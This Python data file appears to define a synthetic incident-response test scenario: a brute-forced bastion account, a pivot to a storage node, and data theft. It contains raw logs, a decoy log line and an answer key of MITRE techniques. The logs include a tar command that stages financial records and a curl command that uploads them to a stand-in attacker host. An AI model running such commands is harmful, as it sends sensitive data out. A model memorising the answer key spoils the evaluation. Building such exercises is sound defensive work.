"""Scenario 5: Bastion Account Compromise -> Data Staging -> Covert Exfiltration (FR-33)."""

SCENARIO_5_DATA = {
    "title": "Scenario 5: Bastion Account Compromise and Cloud Storage Exfiltration",
    "description": "An attacker targets a service account on an edge bastion host (185.220.101.5), pivots across internal storage nodes (storage-01), stages customer data, and conducts exfiltration over web endpoints.",
    "raw_logs": """# Bastion Host Auth Log
2026-11-14T03:10:01Z bastion 185.220.101.5 sshd_auth_attempt FAILURE
2026-11-14T03:10:04Z bastion 185.220.101.5 sshd_auth_attempt FAILURE
2026-11-14T03:10:15Z bastion 185.220.101.5 sshd_auth_attempt SUCCESS
# Internal Storage Access Pivot
2026-11-14T03:15:22Z storage-01 10.0.1.10 ssh_session_init SUCCESS
2026-11-14T03:17:40Z storage-01 deploy tar -czvf /tmp/financial_records.tar.gz /var/data/exports SUCCESS
# Outbound Exfiltration
2026-11-14T03:22:10Z storage-01 deploy curl -X POST -F file=@/tmp/financial_records.tar.gz https://s3-drop.covert-cloud.net/upload SUCCESS
""",
    "contradiction_log_line": """2026-11-14T03:15:23Z storage-01 backup_operator automated_offsite_dr_replication: scheduled_job#9931 SUCCESS
""",
    "answer_key": {
        "ingress_vector": "Brute-force credential compromise on bastion host from 185.220.101.5",
        "privilege_escalation": "Deploy service account access on storage-01",
        "lateral_pivot": "Bastion (10.0.1.10) to storage-01",
        "impact": "Data staging (/tmp/financial_records.tar.gz) and exfiltration via curl",
        "mitre_techniques": ["T1110", "T1078", "T1074", "T1048"],
        "critical_entities": ["185.220.101.5", "bastion", "storage-01", "s3-drop.covert-cloud.net"]
    }
}
